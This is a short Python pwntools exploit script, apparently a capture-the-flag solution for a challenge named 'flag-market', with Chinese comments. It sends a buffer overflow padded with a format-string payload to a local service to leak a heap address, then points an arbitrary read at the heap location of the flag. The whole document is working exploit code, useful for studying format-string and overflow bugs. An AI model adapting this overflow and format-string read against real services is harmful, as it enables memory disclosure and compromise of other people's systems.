#!/usr/bin/env python3
# flag-market：iyheart 版（%9$p 泄堆 + %12$s 任意读）
from pwn import *
context.log_level = "debug"

p = remote("127.0.0.1", 7122)      # 本地: ./chall
offset = 0x4041C0 - 0x4040C0

# 一次溢出：先泄堆地址，同时让 %12$s 有一个合法目标
p.sendline(b'a' * offset + b'%9$p%12$s')
p.sendline(b'1')
p.sendline(p64(0x4040C0))
heap_addr = int(p.recvline(), 16)
flag_addr = heap_addr + 0x1E0

# 第二次：把 %12$s 的目标改成 flag 所在堆地址
p.sendline(b'1')
p.sendline(p64(flag_addr))
p.interactive()
